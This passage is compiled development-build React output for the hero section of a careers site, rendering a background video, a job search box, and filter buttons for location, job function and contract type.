        },
        {
            name: "Research & Innovation",
            count: 3
        },
        {
            name: "Sustainable Development",
            count: 2
        },
        {
            name: "Sales",
            count: 1
        }
    ];
    const contractTypes = [
        {
            name: "Permanent Job",
            count: 313
        },
        {
            name: "Internship",
            count: 118
        },
        {
            name: "Temporary Job",
            count: 52
        },
        {
            name: "Apprenticeship",
            count: 4
        }
    ];
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
        className: "w-full min-h-screen bg-white",
        children: [
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("section", {
                className: "relative w-full h-screen overflow-hidden",
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("video", {
                        ref: heroVideoRef,
                        className: "absolute inset-0 w-full h-full object-cover",
                        autoPlay: true,
                        muted: true,
                        loop: true,
                        playsInline: true,
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("source", {
                            src: "/Video/video1.mp4",
                            type: "video/mp4"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                            lineNumber: 347,
                            columnNumber: 5
                        }, ("TURBOPACK compile-time value", void 0))
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                        lineNumber: 339,
                        columnNumber: 3
                    }, ("TURBOPACK compile-time value", void 0)),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "absolute inset-0 bg-gradient-to-b from-black/20 via-transparent to-black/40"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                        lineNumber: 350,
                        columnNumber: 3
                    }, ("TURBOPACK compile-time value", void 0)),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "relative inset-0 bottom-0 z-30 h-full flex flex-col",
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                className: "flex-1"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                lineNumber: 353,
                                columnNumber: 5
                            }, ("TURBOPACK compile-time value", void 0)),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                className: "pb-72 px-4 lg:pb-72 pb-8",
                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                    className: "w-full lg:w-[80%] mx-auto bg-white rounded-[2rem] lg:rounded-[2rem] rounded-3xl p-4 lg:p-4 p-6",
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("h2", {
                                            className: "text-center text-[1.5rem] md:text-[2rem] lg:text-[2rem] text-xl font-[lvr] mb-3 lg:mb-3 mb-4 px-8 lg:px-8 px-0 text-black tracking-tight",
                                            children: "Your next journey starts here"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                            lineNumber: 357,
                                            columnNumber: 9
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                            className: "w-full border-b mb-3 lg:mb-3 mb-4"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                            lineNumber: 360,
                                            columnNumber: 9
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                            className: "hidden lg:flex flex-col lg:flex-row items-stretch rounded-full overflow-hidden mx-auto max-w-full",
                                            children: [
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                    className: "relative border border-gray-200 rounded-full",
                                                    style: {
                                                        width: '23%'
                                                    },
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("label", {
                                                            htmlFor: "fieldID",
                                                            className: "sr-only",
                                                            children: "Search by job title or keyword"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 365,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("input", {
                                                            id: "fieldID",
                                                            type: "search",
                                                            placeholder: "Search by job title or keyword",
                                                            className: "w-full h-full px-6 py-2 focus:outline-none bg-transparent font-[lvr] text-base placeholder:text-gray-400",
                                                            autoComplete: "off",
                                                            autoCorrect: "off",
                                                            autoCapitalize: "off",
                                                            spellCheck: "false",
                                                            title: "Search by job title or keyword"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 366,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                            className: "absolute right-4 top-1/2 -translate-y-1/2 w-4 h-4 text-gray-400",
                                                            fill: "none",
                                                            stroke: "currentColor",
                                                            viewBox: "0 0 24 24",
                                                            children: [
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("circle", {
                                                                    cx: "11",
                                                                    cy: "11",
                                                                    r: "8",
                                                                    strokeWidth: "2"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 378,
                                                                    columnNumber: 15
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                    strokeLinecap: "round",
                                                                    strokeLinejoin: "round",
                                                                    strokeWidth: "2",
                                                                    d: "M21 21l-4.35-4.35"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 379,
                                                                    columnNumber: 15
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            ]
                                                        }, void 0, true, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 377,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    ]
                                                }, void 0, true, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 364,
                                                    columnNumber: 11
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                    type: "button",
                                                    onClick: ()=>setShowCountryModal(true),
                                                    "aria-label": "Select a Country/Region/City",
                                                    className: "flex items-center justify-between px-4 py-2 text-sm font-light hover:bg-gray-50 transition-colors border-r border-gray-200",
                                                    style: {
                                                        width: '23%'
                                                    },
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                            className: "text-gray-900 font-[lvr]",
                                                            children: "Country/Region/City"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 389,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                            className: "flex items-center gap-2 font-[lvr]",
                                                            children: [
                                                                selectedCountries.length + selectedRegions.length + selectedCities.length > 0 && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                                    className: "text-xs text-gray-900",
                                                                    children: selectedCountries.length + selectedRegions.length + selectedCities.length
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 392,
                                                                    columnNumber: 17
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                                    width: "24",
                                                                    height: "24",
                                                                    viewBox: "0 0 24 24",
                                                                    "aria-hidden": "true",
                                                                    role: "img",
                                                                    xmlns: "http://www.w3.org/2000/svg",
                                                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                        d: "M9 6l6 6-6 6",
                                                                        fill: "none",
                                                                        stroke: "currentColor",
                                                                        strokeWidth: "2",
                                                                        strokeLinecap: "round",
                                                                        strokeLinejoin: "round"
                                                                    }, void 0, false, {
                                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                        lineNumber: 396,
                                                                        columnNumber: 17
                                                                    }, ("TURBOPACK compile-time value", void 0))
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 395,
                                                                    columnNumber: 15
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            ]
                                                        }, void 0, true, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 390,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    ]
                                                }, void 0, true, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 383,
                                                    columnNumber: 11
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                    type: "button",
                                                    onClick: ()=>setShowJobModal(true),
                                                    "aria-label": "Select a job function type",
                                                    className: "flex items-center justify-between px-4 py-2 text-sm font-light hover:bg-gray-50 transition-colors border-r border-gray-200",
                                                    style: {
                                                        width: '16%'
                                                    },
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                            className: "text-gray-900 font-[lvr]",
                                                            children: "Job functions"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 408,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                            className: "flex items-center gap-2 font-[lvr]",
                                                            children: [
                                                                selectedJobs.length > 0 && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                                    className: "text-xs text-gray-900",
                                                                    children: selectedJobs.length
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 411,
                                                                    columnNumber: 17
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                                    width: "24",
                                                                    height: "24",
                                                                    viewBox: "0 0 24 24",
                                                                    "aria-hidden": "true",
                                                                    role: "img",
                                                                    xmlns: "http://www.w3.org/2000/svg",
                                                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                        d: "M9 6l6 6-6 6",
                                                                        fill: "none",
                                                                        stroke: "currentColor",
                                                                        strokeWidth: "2",
                                                                        strokeLinecap: "round",
                                                                        strokeLinejoin: "round"
                                                                    }, void 0, false, {
                                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                        lineNumber: 414,
                                                                        columnNumber: 17
                                                                    }, ("TURBOPACK compile-time value", void 0))
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 413,
                                                                    columnNumber: 15
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            ]
                                                        }, void 0, true, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 409,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    ]
                                                }, void 0, true, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 402,
                                                    columnNumber: 11
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                    type: "button",
                                                    onClick: ()=>setShowContractModal(true),
                                                    "aria-label": "Select a contract type",
                                                    className: "flex items-center justify-between px-4 py-2 text-sm font-light hover:bg-gray-50 transition-colors border-r border-gray-200",
                                                    style: {
                                                        width: '18%'
                                                    },
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                            className: "text-gray-900 font-[lvr]",
                                                            children: "Contract type"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 425,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                            className: "flex items-center gap-2 font-[lvr]",
                                                            children: [
                                                                selectedContracts.length > 0 && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                                    className: "text-xs text-gray-900",
                                                                    children: selectedContracts.length
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 428,
                                                                    columnNumber: 17
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                                    width: "24",
                                                                    height: "24",
                                                                    viewBox: "0 0 24 24",
                                                                    "aria-hidden": "true",
                                                                    role: "img",
                                                                    xmlns: "http://www.w3.org/2000/svg",
                                                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                        d: "M9 6l6 6-6 6",
                                                                        fill: "none",
                                                                        stroke: "currentColor",
                                                                        strokeWidth: "2",
                                                                        strokeLinecap: "round",
                                                                        strokeLinejoin: "round"
                                                                    }, void 0, false, {
                                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                        lineNumber: 432,
                                                                        columnNumber: 17
                                                                    }, ("TURBOPACK compile-time value", void 0))
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 431,
                                                                    columnNumber: 15
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            ]
                                                        }, void 0, true, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 426,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    ]
                                                }, void 0, true, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 419,
                                                    columnNumber: 11
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                    onClick: handleApplyClick,
                                                    className: "px-4 py-[15px] ml-5 mr-3 bg-black text-white rounded-full text-sm font-light hover:bg-gray-800 transition-colors border-r border-gray-200",
                                                    style: {
                                                        width: '13%'
                                                    },
                                                    children: "Apply"
                                                }, void 0, false, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 438,
                                                    columnNumber: 11
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                    "aria-label": "Set an alert",
                                                    type: "button",
                                                    className: "flex items-center justify-center hover:bg-gray-50 transition-colors border border-black rounded-full",
                                                    style: {
                                                        width: '4%'
                                                    },
                                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                        version: "1.1",
                                                        "aria-hidden": "true",
                                                        focusable: "false",
                                                        xmlns: "http://www.w3.org/2000/svg",
                                                        xmlnsXlink: "http://www.w3.org/1999/xlink",
                                                        fill: "none",
                                                        viewBox: "-.03 -.03 13.57 16.05",
                                                        className: "w-4 h-4",
                                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                            fill: "currentColor",
                                                            d: "M8.692 14.112c-.101 1.138-.823 1.848-1.87 1.887-1.049.038-1.829-.67-2.03-1.887zM6.084.244c.733-.528 1.66-.162 1.763.74.028.497.028.996 0 1.493a3 3 0 0 0 .403.19c2.144.624 3.435 2.067 3.915 4.208.21.93.232 1.902.338 2.855.068.602.133 1.195.205 1.871.519.316 1.064 1.181.652 1.79-.239.343-.753.376-1.165.377H1.572a4.535 4.535 0 0 1-.606-.035C.024 13.6-.292 12.812.3 12.045c.158-.176.328-.34.51-.493.152-1.434.279-2.892.475-4.341a5.43 5.43 0 0 1 3.73-4.483c.18-.066.379-.12.631-.196v-1.37c-.018-.36.147-.705.437-.918z"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 447,
                                                            columnNumber: 15
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    }, void 0, false, {
                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                        lineNumber: 446,
                                                        columnNumber: 13
                                                    }, ("TURBOPACK compile-time value", void 0))
                                                }, void 0, false, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 445,
                                                    columnNumber: 11
                                                }, ("TURBOPACK compile-time value", void 0))
                                            ]
                                        }, void 0, true, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                            lineNumber: 363,
                                            columnNumber: 9
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                            className: "flex lg:hidden flex-col gap-3",
                                            children: [
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                    className: "relative border border-gray-200 rounded-full",
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("label", {
                                                            htmlFor: "fieldID-mobile",
                                                            className: "sr-only",
                                                            children: "Search by job title or keyword"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 455,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("input", {
                                                            id: "fieldID-mobile",
                                                            type: "search",
                                                            placeholder: "Search by job title or keyword",
                                                            className: "w-full h-full px-6 py-3 focus:outline-none bg-transparent font-[lvr] text-sm placeholder:text-gray-400",
                                                            autoComplete: "off",
                                                            autoCorrect: "off",
                                                            autoCapitalize: "off",
                                                            spellCheck: "false",
                                                            title: "Search by job title or keyword"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 456,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                            className: "absolute right-4 top-1/2 -translate-y-1/2 w-4 h-4 text-gray-400",
                                                            fill: "none",
                                                            stroke: "currentColor",
                                                            viewBox: "0 0 24 24",
                                                            children: [
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("circle", {
                                                                    cx: "11",
                                                                    cy: "11",
                                                                    r: "8",
                                                                    strokeWidth: "2"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 468,
                                                                    columnNumber: 15
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                    strokeLinecap: "round",
                                                                    strokeLinejoin: "round",
                                                                    strokeWidth: "2",
                                                                    d: "M21 21l-4.35-4.35"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 469,
                                                                    columnNumber: 15
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            ]
                                                        }, void 0, true, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 467,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    ]
                                                }, void 0, true, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 454,
                                                    columnNumber: 11
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                    type: "button",
                                                    onClick: ()=>setShowCountryModal(true),
                                                    "aria-label": "Select a Country/Region/City",
                                                    className: "flex items-center justify-between px-6 py-3 text-sm font-light hover:bg-gray-50 transition-colors border border-gray-200 rounded-full",
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                            className: "text-gray-900 font-[lvr]",
                                                            children: "Country/Region/City"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 478,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0)),
